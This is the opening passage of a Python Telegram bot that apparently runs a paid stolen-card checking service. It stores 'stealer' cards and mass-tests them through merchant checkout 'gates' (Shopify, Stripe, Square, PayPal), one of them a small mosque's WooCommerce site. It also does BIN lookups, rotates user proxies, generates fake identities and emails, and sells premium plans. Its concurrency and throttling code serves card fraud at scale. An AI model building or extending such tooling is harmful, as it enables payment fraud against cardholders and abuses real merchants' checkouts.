import asyncio
import gzip
import html
import io
import json
import logging
import math
import os
import random
import sys
import re
import signal
import tempfile
import threading
import time
import weakref
from collections import Counter, deque
from datetime import datetime, timezone
from urllib import request as _url_request, error as _url_error, parse as _url_parse

import aiohttp
from aiogram import Bot, Dispatcher, executor, types
from aiogram.utils.exceptions import (
    MessageNotModified, MessageToEditNotFound, InvalidQueryID, RetryAfter,
)
from aiogram.contrib.fsm_storage.memory import MemoryStorage
from aiogram.dispatcher import FSMContext
from aiogram.dispatcher.filters.state import State, StatesGroup
from aiogram.dispatcher.middlewares import BaseMiddleware
from aiogram.dispatcher.handler import CancelHandler

from database import (
    init_db, get_all_plans, get_plan, save_plan, delete_plan, set_plan_gate,
    generate_key, redeem_key, get_premium, save_premium, delete_premium,
    get_all_premium,
    premium_payload_from_plan, KEY_PREFIX,
    get_all_known_users, track_user,
    record_charge, get_top_chargers, get_user_charges,
    db_get_setting, db_set_setting,
    db_get_user_proxies, db_add_user_proxy, db_remove_user_proxy,
    save_stealer_card, save_stealer_cards_bulk, get_stealer_cards,
    get_settings, set_setting,
    create_order, get_order, update_order_status,
    is_spoiler_enabled, set_spoiler,
    describe_state,
    DUMP_VERSION, dump_all_to_dict, restore_all_from_dict,
    stream_dump_to_json_gz,
)

from loadbalancer.engine_pool import ShopifyEnginePool
from loadbalancer import error_taxonomy as _tax
from st_auth import run_check as st_run_check, classify as st_classify, should_retry as st_should_retry
import sq_gate
import pp_gate
from random_identity import (
    RANDOMUSER_COUNTRY_NAMES, generate_random_identity,
    generate_random_identity_plus, normalize_country_code,
)
import fakemail_tools as _fakemail
from join_guard import JoinGuard
from json_bomb_guard import install_polling_safety
from tg_throttle import install_send_throttle
from expiry_checker import start_expiry_checker

import concurrent.futures
import functools

# ── Config ────────────────────────────────────────────────────────────────────
# Credential: set BOT_TOKEN in the environment. The default is a non-working
# placeholder (shape-valid only so the module imports with no token set).
BOT_TOKEN = os.environ.get("BOT_TOKEN", "0:BOT_TOKEN_NOT_SET")
OWNER_ID = int(os.getenv("OWNER_ID", "0"))
# Extra owners share every owner-only power; OWNER_ID stays the primary account
# that receives the shop/feedback notifications. Comma/space-separated in the env.
EXTRA_OWNER_IDS = frozenset(int(x) for x in os.getenv("EXTRA_OWNER_IDS", "").replace(",", " ").split())
OWNER_IDS = frozenset({OWNER_ID}) | EXTRA_OWNER_IDS


def _is_owner(user_id) -> bool:
    """True for OWNER_ID and every EXTRA_OWNER_IDS entry."""
    try:
        return int(user_id) in OWNER_IDS
    except (TypeError, ValueError):
        return False

ALLOWED_GROUP = int(os.getenv("ALLOWED_GROUP", "0"))
REQUIRED_CHANNEL = int(os.getenv("REQUIRED_CHANNEL", "0"))
GROUP_JOIN_LINK = os.getenv("GROUP_JOIN_LINK", "")
CHANNEL_JOIN_LINK = os.getenv("CHANNEL_JOIN_LINK", "")

# Heavy gate checks occupy a worker thread for their whole HTTP round-trip
# (seconds to minutes). They must not share an executor queue with short DB/file
# calls: once a shared queue fills, the event loop remains alive but every user
# interaction waits behind old gate jobs. Separate executors provide real control-
# plane isolation, while global and per-gate semaphores bound heavy concurrency.
_THREAD_POOL_SIZE = int(os.getenv("THREAD_POOL_SIZE", "200"))
_HEAVY_MAX = int(os.getenv("HEAVY_MAX", "160"))
_FAST_POOL_SIZE = int(os.getenv(
    "FAST_THREAD_POOL_SIZE", str(max(16, _THREAD_POOL_SIZE - _HEAVY_MAX))
))
_HEAVY_POOL_SIZE = int(os.getenv("HEAVY_THREAD_POOL_SIZE", str(_HEAVY_MAX)))
_PROGRESS_EDIT_INTERVAL = float(os.getenv("PROGRESS_EDIT_INTERVAL", "1.0"))
_PROGRESS_EDITS_PER_SECOND = float(os.getenv("PROGRESS_EDITS_PER_SECOND", "20"))
_PROGRESS_EDIT_TIMEOUT = float(os.getenv("PROGRESS_EDIT_TIMEOUT", "5"))
_next_progress_edit = 0.0
# How long a gate call may sit in the semaphore queue before it is reported as
# "busy". This must stay well below the caller's own timeout budget, otherwise
# queued work is reported as an engine timeout although it never ran.
_HEAVY_QUEUE_TIMEOUT = float(os.getenv("HEAVY_QUEUE_TIMEOUT", "300"))
# Telegram Bot API is the hard wall at scale: retry flood-waits instead of
# dropping final messages, and cap in-flight requests so one burst cannot open
# hundreds of sockets.
_API_MAX_INFLIGHT = int(os.getenv("API_MAX_INFLIGHT", "64"))
_API_RETRY_LIMIT = int(os.getenv("API_RETRY_LIMIT", "3"))
# Engine checkout requests are async (aiohttp), not thread-pool jobs. Each of
# the 16 Heroku hosts gets its own hard slot count (200), and the aggregate cap
# is the full pool (3200). The load balancer in loadbalancer/engine_pool.py
# assigns work to the least-loaded healthy host (power-of-2-choices over the
# health-aware score), so one slow dyno cannot make the other 15 idle.
# Per-run concurrency /msh is fixed to the plan's `workers` (free mode = 40).
_ENGINE_ENDPOINT_CONCURRENCY = max(
    1, int(os.getenv("ENGINE_ENDPOINT_CONCURRENCY", "200")))
_ENGINE_MAX_CONCURRENCY = max(
    1, int(os.getenv("ENGINE_MAX_CONCURRENCY", "3200")))
_ENGINE_QUEUE_TIMEOUT = float(os.getenv("ENGINE_QUEUE_TIMEOUT", "20"))
_PROXY_PARK_TTL = float(os.getenv("PROXY_PARK_TTL", "30"))
_RETRY_BACKOFF_BASE = float(os.getenv("RETRY_BACKOFF_BASE", "1.0"))

# Hard ceiling on any single Telegram API call, including the getUpdates
# long-poll (which idles ~60s normally). A silently-dead keepalive socket used
# to hold the poller forever; this bounds it and forces a fresh connection.
_API_REQUEST_TIMEOUT = float(os.getenv("API_REQUEST_TIMEOUT", "90"))

def _claim_progress_edit_slot() -> bool:
    """Non-blocking process-wide budget for disposable progress messages.

    Telegram applies bot-wide limits. Queueing stale progress edits behind that
    limit makes final messages and commands look frozen, so overload is
    deliberately coalesced by dropping intermediate refreshes.
    """
    global _next_progress_edit
    if _PROGRESS_EDITS_PER_SECOND <= 0:
        return True
    now = time.monotonic()
    if now < _next_progress_edit:
        return False
    _next_progress_edit = now + (1.0 / _PROGRESS_EDITS_PER_SECOND)
    return True

# Fire-and-forget notifications (hit messages, promo posts, charge counters).
# They must never sit on a mass-check worker: a Telegram RetryAfter used to
# freeze one of the configured check slots for up to a minute.
_background_tasks: set[asyncio.Task] = set()


def _spawn_background(coro) -> asyncio.Task:
    task = asyncio.create_task(coro)
    _background_tasks.add(task)
    task.add_done_callback(_background_tasks.discard)
    return task


# Separate pools keep short DB/file work responsive while gate threads are busy.
# The fast pool is installed on the running loop; gate work always targets the
# heavy pool explicitly.
_FAST_WORKER_POOL = concurrent.futures.ThreadPoolExecutor(
    max_workers=_FAST_POOL_SIZE, thread_name_prefix="fast"
)
_HEAVY_WORKER_POOL = concurrent.futures.ThreadPoolExecutor(
    max_workers=_HEAVY_POOL_SIZE, thread_name_prefix="gate"
)

def _install_worker_pool(loop: asyncio.AbstractEventLoop) -> None:
    # DB, file and short helper calls use the default executor. Gate calls are
    # submitted explicitly to _HEAVY_WORKER_POOL, so a gate backlog can never
    # get ahead of latency-sensitive DB work in the same FIFO executor queue.
    loop.set_default_executor(_FAST_WORKER_POOL)

async def _run_heavy_thread(func, *args, **kwargs):
    loop = asyncio.get_running_loop()
    call = functools.partial(func, *args, **kwargs)
    return await loop.run_in_executor(_HEAVY_WORKER_POOL, call)

# Global concurrency limiter for heavy gate checks. Created lazily on first use so
# it binds to the running event loop.
_heavy_sem: asyncio.Semaphore | None = None

def _get_heavy_sem() -> asyncio.Semaphore:
    global _heavy_sem
    if _heavy_sem is None:
        _heavy_sem = asyncio.Semaphore(_HEAVY_MAX)
    return _heavy_sem

async def _heavy(func, *args, **kwargs):
    """Run a blocking gate-check function in a worker thread, bounded by the global
    heavy-op semaphore so long checks never starve DB/UI work of threads. No
    per-gate isolation — use `_heavy_gate(gate, ...)` for gate-tagged calls so
    one noisy gate cannot monopolise the global pool."""
    async with _get_heavy_sem():
        return await _run_heavy_thread(func, *args, **kwargs)

# ── Per-gate load balancer + user-cancel (ported from jsxchk/Bot) ────────────
# Two-tier caps: a per-gate semaphore *below* the global heavy semaphore.
# One saturated gate takes at most _DEFAULT_GATE_MAX slots; the rest of the
# global heavy pool stays available for other gates. DB/UI work is isolated in
# the separate fast executor above.
_DEFAULT_GATE_MAX = int(os.getenv("GATE_MAX", "80"))
_GATE_MAX_OVERRIDES: dict[str, int] = {
    # tighten per gate if it needs stricter concurrency than default
    # example: "paypal": 3,
    "bin": 40,
    # shortcut: masjidjafaratl.com is one small WooCommerce site -- too much
    # concurrency gets the IP/account pattern rate-limited or blocked.
    "st": 3,
    "mst": 5,  # matches _MST_CONCURRENCY -- /mst runs this many cards at once
    "co": 3,
    "sq": 3,
    "pp": 3,
}
_gate_sems: dict[str, asyncio.Semaphore] = {}
_draining_heavy_tasks: set[asyncio.Task] = set()

def _get_gate_sem(gate: str) -> asyncio.Semaphore:
    sem = _gate_sems.get(gate)
    if sem is None:
        limit = _GATE_MAX_OVERRIDES.get(gate, _DEFAULT_GATE_MAX)
        sem = asyncio.Semaphore(limit)
        _gate_sems[gate] = sem
    return sem

async def _heavy_gate(gate: str, func, *args, **kwargs):
    """Same as _heavy but adds a per-gate cap on top of the global cap. Acquires
    gate sem first so gate saturation queues quickly without holding a global
    slot; the global semaphore bounds total heavy resource use."""
    async with _get_gate_sem(gate):
        async with _get_heavy_sem():
            return await _run_heavy_thread(func, *args, **kwargs)

class HeavyQueueTimeout(Exception):
    """No gate/global slot became available inside the queue budget.

    Distinct from asyncio.TimeoutError on purpose: a check that never started
    must not be reported as an engine timeout, and must not be retried three
    times on top of an already saturated queue.
    """


async def _safe_heavy(gate: str, func, *args, timeout: float = 120.0,
                      queue_timeout: float | None = None, **kwargs):
    """Run a heavy call with separate queue and execution timeouts.

    The queue wait is budgeted on its own. It used to share one 180s budget with
    the HTTP round-trip, so on a loaded gate almost every check "timed out"
    while still queued and the engine never saw it.

    Python cannot terminate a function already running in a worker thread. The
    shield keeps the semaphore-owning task alive until that thread truly exits,
    so a timeout can never let repeated calls bypass the caps: the slots are
    released by the done-callback, exactly once.
    """
    queue_budget = _HEAVY_QUEUE_TIMEOUT if queue_timeout is None else queue_timeout
    gate_sem = _get_gate_sem(gate)
    heavy_sem = _get_heavy_sem()

    try:
        await asyncio.wait_for(gate_sem.acquire(), timeout=queue_budget)
    except asyncio.TimeoutError as exc:
        raise HeavyQueueTimeout(
            f"{gate} queue is busy (no free slot in {queue_budget:g}s)") from exc

    try:
        await asyncio.wait_for(heavy_sem.acquire(), timeout=queue_budget)
    except asyncio.TimeoutError as exc:
        gate_sem.release()
        raise HeavyQueueTimeout(
            f"{gate} queue is busy (global heavy cap reached)") from exc
    except BaseException:
        gate_sem.release()
        raise

    try:
        task = asyncio.create_task(_run_heavy_thread(func, *args, **kwargs))
    except BaseException:
        heavy_sem.release()
        gate_sem.release()
        raise
    _draining_heavy_tasks.add(task)

    def _heavy_done(done: asyncio.Task) -> None:
        _draining_heavy_tasks.discard(done)
        if not done.cancelled():
            try:
                done.exception()
            except Exception:
                pass
        heavy_sem.release()
        gate_sem.release()

    task.add_done_callback(_heavy_done)
    return await asyncio.wait_for(asyncio.shield(task), timeout=timeout)

# ── Proxy helpers ─────────────────────────────────────────────────────────────

def get_user_proxies(user_id: int) -> list:
    return db_get_user_proxies(user_id)

def add_user_proxy(user_id: int, proxy: str) -> None:
    db_add_user_proxy(user_id, proxy)

def remove_user_proxy(user_id: int, proxy: str | None = None) -> bool:
    db_remove_user_proxy(user_id, proxy)
    return True

# Redact any Telegram bot token before error text is shown to users or logged:
# aiohttp/aiogram download errors embed the file URL (…/bot<TOKEN>/…), which
# would otherwise leak the token when a large/too-big upload fails.
_TG_TOKEN_RE = re.compile(r"(?:bot)?\d{6,12}:[A-Za-z0-9_-]{30,}")


def _safe_err(e, limit: int = 300) -> str:
    """str(e) with any bot token redacted and length-capped — safe for display."""
    return _TG_TOKEN_RE.sub("***", str(e))[:limit]


_PROXY_SCHEME_RE = re.compile(r"^([A-Za-z][A-Za-z0-9+.\-]*)://")


def _parse_proxy_parts(proxy: str) -> tuple[str, str, str, str | None, str | None] | None:
    """Parse every proxy shape users paste into (scheme, host, port, user, pass).

    Accepted:
        host:port
        host:port:user:pass
        scheme://host:port
        scheme://host:port:user:pass      (e.g. http://fi-esp...:8080:user:pass)
        scheme://user:pass@host:port
        user:pass@host:port
        [ipv6]:port[:user:pass]

    Passwords may contain ':' (everything after the 3rd field is the password).
    Returns None when the value cannot be a proxy, so callers can reject it
    instead of silently dropping it later.
    """
    raw = (proxy or "").strip().strip('"').strip("'")
    if not raw:
        return None

    scheme = "http"
    m = _PROXY_SCHEME_RE.match(raw)
    if m:
        scheme = m.group(1).lower()
        raw = raw[m.end():]

    raw = raw.strip().rstrip("/")
    if not raw:
        return None

    user: str | None = None
    password: str | None = None

    # URL auth form: user:pass@host:port. Only consume the '@' when the tail
    # really is host:port, so passwords containing '@' still parse as fields.
    if "@" in raw:
        auth, hostpart = raw.rsplit("@", 1)
        hp = hostpart.split(":")
        looks_host_port = len(hp) == 2 and bool(hp[0]) and hp[1].isdigit()
        if not looks_host_port and hostpart.startswith("["):
            end = hostpart.find("]")
            if end >= 0 and hostpart[end + 1:].startswith(":"):
                looks_host_port = hostpart[end + 2:].isdigit()
        if looks_host_port and ":" in auth:
            user, password = auth.split(":", 1)
            raw = hostpart

    if raw.startswith("["):
        # IPv6 literal: [::1]:8080[:user:pass]
        end = raw.find("]")
        if end < 0:
            return None
        host = raw[:end + 1]
        tail = raw[end + 1:]
        if not tail.startswith(":"):
            return None
        fields = tail[1:].split(":")
        if not fields or not fields[0].isdigit():
            return None
        port = fields[0]
        if user is None and len(fields) >= 3:
            user = fields[1]
            password = ":".join(fields[2:])
        elif user is not None and len(fields) != 1:
            return None
    else:
        fields = raw.split(":")
        if len(fields) < 2:
            return None
        host, port = fields[0], fields[1]
        if user is None and len(fields) >= 4:
            user = fields[2]
            password = ":".join(fields[3:])
        elif user is None and len(fields) == 3:
            return None          # host:port:user without a password
        elif user is not None and len(fields) != 2:
            return None

    if not host or not port.isdigit():
        return None
    port_num = int(port)
    if not (0 < port_num < 65536):
        return None
    if user is not None and (not user or not password):
        return None
    return scheme, host, str(port_num), user, password


def _canonical_proxy(proxy: str) -> str | None:
    """Storage form: host:port[:user:pass], scheme only when not plain HTTP.

    The Go engine expects the raw host:port[:user:pass] form, so HTTP proxies
    stay scheme-less. HTTPS/SOCKS keep their scheme for validation; the engine
    form is produced by proxy_for_engine().
    """
    parts = _parse_proxy_parts(proxy)
    if not parts:
        return None
    scheme, host, port, user, password = parts
    base = f"{host}:{port}"
    if user is not None:
        base += f":{user}:{password}"
    return f"{scheme}://{base}" if scheme != "http" else base


def proxy_for_engine(proxy: str) -> str | None:
    """Raw host:port[:user:pass] passed to the Go engine query string."""
    parts = _parse_proxy_parts(proxy)
    if not parts:
        return None
    _, host, port, user, password = parts
    raw = f"{host}:{port}"
    if user is not None:
        raw += f":{user}:{password}"
    return raw


def format_proxy(proxy: str) -> str | None:
    """Normalised proxy URL for aiohttp (scheme://user:pass@host:port)."""
    parts = _parse_proxy_parts(proxy)
    if not parts:
        return None
    scheme, host, port, user, password = parts
    auth = ""
    if user is not None:
        auth = (
            f"{_url_parse.quote(user, safe='')}:"
            f"{_url_parse.quote(password or '', safe='')}@"
        )
    return f"{scheme}://{auth}{host}:{port}"

_proxy_session: aiohttp.ClientSession | None = None


def _get_proxy_session() -> aiohttp.ClientSession:
    """Shared session for proxy validation.

    The old code created a ClientSession (and TLS context) per probe. With a
    few hundred proxies that dominated the event loop and a single "Check"
    press blocked the user for 40+ seconds. One keep-alive session is enough:
    each request still goes out through its own proxy.
    """
    global _proxy_session
    if _proxy_session is None or _proxy_session.closed:
        _proxy_session = aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(limit=256, limit_per_host=0, ttl_dns_cache=300),
            timeout=aiohttp.ClientTimeout(total=15, connect=10),
            trust_env=False,
        )
    return _proxy_session


async def validate_proxy(proxy_str: str) -> dict:
    # These proxies are consumed by the engine (that's what /sh uses), which may
    # be the only origin they accept — purchased proxies are commonly bound to
    # the engine's IP, so a direct probe from the bot host can never connect.
    # A well-formed proxy is therefore accepted; the probe is informational only
    # (fills IP/ping when it happens to be reachable from here).
    result = {"proxy": proxy_str, "status": "Dead", "response_time": None, "ip": None, "error": None}
    proxy_url = format_proxy(proxy_str)
    if not proxy_url:
        result["error"] = "Invalid format"
        return result
    result["status"] = "Alive"
    try:
        start = time.perf_counter()
        # HTTPS through the proxy = real CONNECT + TLS handshake, same path the
        # engine uses. Cloudflare trace returns the proxy's exit IP as text and
        # works over TLS 1.2/1.3, unlike plain-IP echo services that some
        # providers block or MITM.
        async with _get_proxy_session().get(
            "https://www.cloudflare.com/cdn-cgi/trace",
            proxy=proxy_url,
            timeout=aiohttp.ClientTimeout(total=15, connect=10),
        ) as r:
            elapsed = round((time.perf_counter() - start) * 1000, 2)
            if r.status == 200:
                body = await r.text()
                info = {}
                for line in body.splitlines():
                    if "=" in line:
                        k, v = line.split("=", 1)
                        info[k.strip()] = v.strip()
                if info.get("ip"):
                    result.update({
                        "response_time": f"{elapsed}ms",
                        "ip": info["ip"],
                        "tls": info.get("tls", ""),
                    })
                else:
                    result["error"] = "Cloudflare TLS OK, no IP in trace"
            else:
                result["error"] = f"Cloudflare TLS HTTP {r.status}"
    except asyncio.TimeoutError:
        result["error"] = "Cloudflare TLS probe timed out from bot"
    except Exception as e:
        result["error"] = f"Cloudflare TLS: {str(e)[:60]}"
    return result

# ── BIN lookup helpers (/bin, /fbin) ──────────────────────────────────────────

_BIN_CACHE: dict[str, tuple[dict, float]] = {}
_BIN_INFLIGHT: dict[str, asyncio.Task] = {}
_NEG_CACHE_TTL = 60.0
# BIN lookup is a blocking urllib call (3 sources, 6s each). It must never run
# in the fast pool: a few uncached BINs would occupy the DB/file threads and
# freeze every handler behind them.
_BIN_LOOKUP_TIMEOUT = float(os.getenv("BIN_LOOKUP_TIMEOUT", "40"))
_BIN_QUEUE_TIMEOUT = float(os.getenv("BIN_QUEUE_TIMEOUT", "60"))

def _extract_bin6(bin_template: str) -> str | None:
    digits = "".join(ch for ch in (bin_template or "") if ch.isdigit())
    if len(digits) < 6:
        return None
    return digits[:6]

# BIN APIs return CLDR long names ("United States of America (the)"); the UI
# shows a short, conventional name instead.
_COUNTRY_NAME_FIXES = {
    "united states of america": "United States",
    "united states of america (the)": "United States",
    "united states": "United States",
    "united kingdom of great britain and northern ireland": "United Kingdom",
    "united kingdom of great britain and northern ireland (the)": "United Kingdom",
    "russian federation": "Russia",
    "korea (the republic of)": "South Korea",
    "republic of korea": "South Korea",
    "korea (the democratic people's republic of)": "North Korea",
    "iran (islamic republic of)": "Iran",
    "viet nam": "Vietnam",
    "czechia": "Czech Republic",
    "türkiye": "Turkey",
    "turkiye": "Turkey",
    "syrian arab republic": "Syria",
    "bolivia (plurinational state of)": "Bolivia",
    "venezuela (bolivarian republic of)": "Venezuela",
    "tanzania, united republic of": "Tanzania",
    "moldova (the republic of)": "Moldova",
    "lao people's democratic republic": "Laos",
    "congo (the democratic republic of the)": "DR Congo",
    "democratic republic of the congo": "DR Congo",
    "taiwan (province of china)": "Taiwan",
    "brunei darussalam": "Brunei",
    "cabo verde": "Cape Verde",
    "côte d'ivoire": "Ivory Coast",
    "cote d'ivoire": "Ivory Coast",
    "united arab emirates (the)": "United Arab Emirates",
    "netherlands (the)": "Netherlands",
    "philippines (the)": "Philippines",
    "bahamas (the)": "Bahamas",
    "gambia (the)": "Gambia",
    "comoros (the)": "Comoros",
    "niger (the)": "Niger",
    "sudan (the)": "Sudan",
    "republic of north macedonia": "North Macedonia",
}

def _clean_country_name(name: str) -> str:
    raw = str(name or "").strip()
    if not raw:
        return raw
    fixed = _COUNTRY_NAME_FIXES.get(raw.lower())
    if fixed:
        return fixed
    # Generic fallback for any other "... (the)" form.
    cleaned = re.sub(r"\s*\(the\)\s*$", "", raw, flags=re.I)
    cleaned = re.sub(r"\s*\(the\s+", " (", cleaned, flags=re.I)
    cleaned = re.sub(r"^the\s+", "", cleaned, flags=re.I).strip()
    return _COUNTRY_NAME_FIXES.get(cleaned.lower(), cleaned)

def _extract_country_code(d: dict) -> str:
    for k in ("country_code", "countryCode", "CountryCode", "iso_code2", "ISO", "iso"):
        val = d.get(k)
        if not val or not isinstance(val, str):
            continue
        c = re.sub(r"[^A-Za-z]", "", val).upper()
        if len(c) == 2:
            return c
    country = d.get("country")
    if isinstance(country, str) and len(country) == 2:
        c = country.upper()
        if re.match(r"^[A-Z]{2}$", c):
            return c
    if isinstance(country, dict):
        a2 = country.get("alpha2") or country.get("A2")
        if isinstance(a2, str):
            c = re.sub(r"[^A-Za-z]", "", a2).upper()
            if len(c) == 2:
                return c
    nested = d.get("Country")
    if isinstance(nested, dict):
        a2 = nested.get("A2")
        if isinstance(a2, str):
            c = re.sub(r"[^A-Za-z]", "", a2).upper()
            if len(c) == 2:
                return c
    return ""

_BIN_SOURCES = (
    ("https://lookup.binlist.net/{bin}", "binlist"),
    ("https://bins.antipublic.cc/bins/{bin}", "antipublic"),
    ("https://data.handyapi.com/bin/{bin}", "handyapi"),
)
_BIN_HEADERS = {"Accept-Version": "3", "User-Agent": "Mozilla/5.0"}


def _normalise_bin_payload(bin6: str, source: str, data: dict) -> dict:
    if source == "binlist":
        scheme = (data.get("scheme") or "Unknown").upper()
        btype = data.get("type") or "Unknown"
        bank = (data.get("bank") or {}).get("name") or "Unknown"
        country_obj = data.get("country") or {}
        country = country_obj.get("name") or "Unknown"
        emoji = country_obj.get("emoji") or ""
    elif source == "antipublic":
        scheme = str(data.get("brand") or "Unknown").upper()
        btype = data.get("type") or "Unknown"
        bank = data.get("bank") or "Unknown"
        country = data.get("country_name") or data.get("country") or "Unknown"
        emoji = data.get("country_flag") or ""
    else:
        scheme = str(data.get("Scheme") or data.get("scheme") or "Unknown").upper()
        btype = data.get("Type") or data.get("type") or "Unknown"
        bank = data.get("Issuer") or data.get("bank") or "Unknown"
        country = data.get("Country", {}).get("Name") if isinstance(data.get("Country"), dict) else (data.get("country") or "Unknown")
        emoji = data.get("Country", {}).get("A2") if isinstance(data.get("Country"), dict) else ""

    return {
        "bin": bin6,
        "scheme": scheme,
        "type": btype,
        "bank": bank,
        "country": country,
        "emoji": emoji or "",
        "country_code": _extract_country_code(data),
    }


def _merge_bin_results(bin6: str, results: list[dict]) -> dict:
    if not results:
        return {}

    def _is_known(v: str) -> bool:
        return bool(v and str(v).strip() and str(v).strip().lower() != "unknown")

    merged = {
        "bin": bin6,
        "scheme": "Unknown",
        "type": "Unknown",
        "bank": "Unknown",
        "country": "Unknown",
        "emoji": "",
        "country_code": "",
    }

    for key in ("scheme", "type", "bank", "country", "emoji", "country_code"):
        for r in results:
            if _is_known(r.get(key, "")):
                merged[key] = r[key]
                break

    merged["country"] = _clean_country_name(merged["country"])
    return merged


def _fetch_bin_sync(bin6: str) -> dict:
    """Blocking fallback for callers already inside a thread; the live path is
    `_fetch_bin_async`."""
    results: list[dict] = []
    for url_tpl, source in _BIN_SOURCES:
        req = _url_request.Request(url_tpl.format(bin=bin6), headers=_BIN_HEADERS)
        try:
            with _url_request.urlopen(req, timeout=6) as resp:
                payload = resp.read().decode("utf-8", errors="ignore")
                data = json.loads(payload)
        except (_url_error.URLError, _url_error.HTTPError, TimeoutError, json.JSONDecodeError):
            continue
        results.append(_normalise_bin_payload(bin6, source, data))
    return _merge_bin_results(bin6, results)


_bin_session: aiohttp.ClientSession | None = None


def _get_bin_session() -> aiohttp.ClientSession:
    global _bin_session
    if _bin_session is None or _bin_session.closed:
        _bin_session = aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(
                limit=128,
                limit_per_host=0,
                ttl_dns_cache=300,
            ),
            timeout=aiohttp.ClientTimeout(total=6),
            trust_env=False,
        )
    return _bin_session


async def _fetch_bin_source(source: str, url: str, bin6: str) -> dict | None:
    try:
        async with _get_bin_session().get(url, headers=_BIN_HEADERS) as resp:
            if resp.status != 200:
                return None
            payload = await resp.read()
        data = json.loads(payload.decode("utf-8", errors="ignore"))
    except Exception:
        return None
    if not isinstance(data, dict):
        return None
    return _normalise_bin_payload(bin6, source, data)


async def _fetch_bin_async(bin6: str) -> dict:
    """Query every BIN source at once over one keep-alive session.

    The old path opened three TLS connections per card through urllib, which
    pinned the thread pool under a mass run (py-spy: 83% of samples inside the
    handshake) and made the whole bot feel slow.
    """
    gathered = await asyncio.gather(
        *(_fetch_bin_source(source, tpl.format(bin=bin6), bin6)
          for tpl, source in _BIN_SOURCES),
        return_exceptions=True,
    )
    results = [r for r in gathered if isinstance(r, dict)]
    return _merge_bin_results(bin6, results)


_BIN_CACHE_MAX = 50_000


def _prune_bin_cache() -> None:
    """Keep the BIN cache bounded. Positive entries never expire, so long
    uptime with random BINs would otherwise grow without limit."""
    if len(_BIN_CACHE) <= _BIN_CACHE_MAX:
        return
    now = time.monotonic()
    for key, (info, ts) in list(_BIN_CACHE.items()):
        if not info and (now - ts) >= _NEG_CACHE_TTL:
            _BIN_CACHE.pop(key, None)
    overflow = len(_BIN_CACHE) - _BIN_CACHE_MAX
    if overflow > 0:
        oldest = sorted(_BIN_CACHE.items(), key=lambda kv: kv[1][1])[:overflow]
        for key, _ in oldest:
            _BIN_CACHE.pop(key, None)


async def lookup_bin_info(bin_template: str) -> dict:
    bin6 = _extract_bin6(bin_template)
    if not bin6:
        return {}
    cached = _BIN_CACHE.get(bin6)
    if cached is not None:
        info, ts = cached
        if info or (time.monotonic() - ts) < _NEG_CACHE_TTL:
            return info

    # Collapse concurrent misses for the same BIN into one network fetch: a
    # /msh run with `workers` cards from one bank used to fire that many
    # identical 18-second lookups.
    task = _BIN_INFLIGHT.get(bin6)
    if task is None:
        async def _fetch_and_cache() -> dict:
            try:
                async with _get_gate_sem("bin"):
                    info = await asyncio.wait_for(
                        _fetch_bin_async(bin6), timeout=_BIN_LOOKUP_TIMEOUT)
            except Exception:
                info = {}
            _BIN_CACHE[bin6] = (info, time.monotonic())
            _prune_bin_cache()
            return info

        task = asyncio.create_task(_fetch_and_cache())
        _BIN_INFLIGHT[bin6] = task

        def _bin_done(done: asyncio.Task) -> None:
            if _BIN_INFLIGHT.get(bin6) is done:
                _BIN_INFLIGHT.pop(bin6, None)

        task.add_done_callback(_bin_done)

    return await asyncio.shield(task)

logging.basicConfig(
    level=logging.WARNING,
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
)
logger = logging.getLogger(__name__)
logger.setLevel(logging.INFO)

E_LOADING = '<tg-emoji emoji-id="5303040337059543238">⏳</tg-emoji>'
E_OK      = '<tg-emoji emoji-id="5260726538302660868">✅</tg-emoji>'
E_FAIL    = '<tg-emoji emoji-id="5260342697075416641">❌</tg-emoji>'
E_WARN    = '<tg-emoji emoji-id="5258165702707125574">⚠️</tg-emoji>'
E_BOLT    = '<tg-emoji emoji-id="5296587908906511469">⚡</tg-emoji>'
E_STAR    = '<tg-emoji emoji-id="5359719332542718652">⭐</tg-emoji>'
E_SPARKLE = '<tg-emoji emoji-id="5373346752671804066">✨</tg-emoji>'
E_CAPTCHA = '<tg-emoji emoji-id="5134452506935427991">🔒</tg-emoji>'
E_ALERT   = '<tg-emoji emoji-id="5258382581375723416">❗️</tg-emoji>'
E_SKULL   = '<tg-emoji emoji-id="5343978724079467577">💀</tg-emoji>'
E_SIREN   = '<tg-emoji emoji-id="5120722716260828125">🚨</tg-emoji>'
E_GHOST   = '<tg-emoji emoji-id="4916016466035213359">👻</tg-emoji>'
E_SPARK   = '<tg-emoji emoji-id="5104960787579929462">✨</tg-emoji>'
E_MEDAL   = '<tg-emoji emoji-id="5444931419270839381">🏅</tg-emoji>'
E_UP      = '<tg-emoji emoji-id="5444988177263654261">⬆️</tg-emoji>'
E_GATE    = '<tg-emoji emoji-id="5445388803223091254">⚡️</tg-emoji>'
E_HIT_OK  = '<tg-emoji emoji-id="5123163417326126159">✅</tg-emoji>'
E_HIT_BAD = '<tg-emoji emoji-id="5121063440311386962">❌</tg-emoji>'
E_VERIFIED = '<tg-emoji emoji-id="5357069174512303778">✅</tg-emoji>'
E_CHECKING = '<tg-emoji emoji-id="5445385947069838800">🔲</tg-emoji>'
E_MASS    = '<tg-emoji emoji-id="5118861066981344121">✅</tg-emoji>'
E_REDEEM  = '<tg-emoji emoji-id="5445350109862720603">➡️</tg-emoji>'
E_BLOCK   = '<tg-emoji emoji-id="5447647474984449520">🚫</tg-emoji>'
E_PLAN_OK = '<tg-emoji emoji-id="4916036072560919511">✅</tg-emoji>'
E_CODES   = '<tg-emoji emoji-id="5307554373457440075">💎</tg-emoji>'
E_REDEEM_OK = '<tg-emoji emoji-id="5447242579827523388">✔️</tg-emoji>'
E_ARROW   = '<tg-emoji emoji-id="5296587908906511469">⚡</tg-emoji>'
SEP = "━━━━━━━━━━━━━━━━━━━━"

# ── UI kit ────────────────────────────────────────────────────────────────────
# Telegram renders proportional text, so nothing here pads with spaces. Values
# that must line up (cards, BINs, ids, wallet addresses, counts) go in <code>.
DIV = "───────────────"          # inner rule, lighter than SEP
TAB = "  "                        # label → value gap, two spaces, never more

# Sans-serif bold for labels/titles. Sections written with plain ASCII labels
# ("Total", "Merchant") render exactly like the hand-written bold-unicode ones,
# so the type system stays consistent without touching every message string.
_SB = {}
for _i, _ch in enumerate("ABCDEFGHIJKLMNOPQRSTUVWXYZ"):
    _SB[_ch] = chr(0x1D5D4 + _i)
for _i, _ch in enumerate("abcdefghijklmnopqrstuvwxyz"):
    _SB[_ch] = chr(0x1D5EE + _i)
for _i, _ch in enumerate("0123456789"):
